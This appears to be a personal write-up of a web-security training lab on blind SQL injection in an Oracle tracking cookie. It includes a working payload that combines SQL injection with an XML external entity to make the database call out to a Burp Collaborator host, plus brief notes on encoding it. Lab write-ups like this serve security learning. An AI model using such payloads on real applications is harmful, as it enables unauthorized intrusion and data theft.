---
topic: SQL injection
level: Practitioner
time_spent: 15 mins
Database type: Oracle
date: 30th Nov ,2026
---
**Vulnerability:** 
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

**Payload:**
```
' ||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://bapq9a1auoib4uo4wi3apq84hvnmbcz1.oastify.com"> %remote;]>'),'/l') FROM dual)--
```

- This payload gave a character limit error and we got the internal server error so we encoded it.

![](Blind%20SQL%20injection%20with%20out-of-band%20interaction.md_Attachments/-20261130.png)

- Used the burp collaborator which is only available to the professional version of the burp suite.
- Copied the text from it which is this one:
```
bapq9a1auoib4uo4wi3apq84hvnmbcz1.oastify.com
```

- Added this line in the query and after sending it we received the DNS in the burp collaborator.

![](Blind%20SQL%20injection%20with%20out-of-band%20interaction.md_Attachments/-20261130-1.png)

- And the Lab was solved as we just had to do that for this lab.

![](Blind%20SQL%20injection%20with%20out-of-band%20interaction.md_Attachments/-20261130-2.png)

![](Blind%20SQL%20injection%20with%20out-of-band%20interaction.md_Attachments/-20261130-3.png)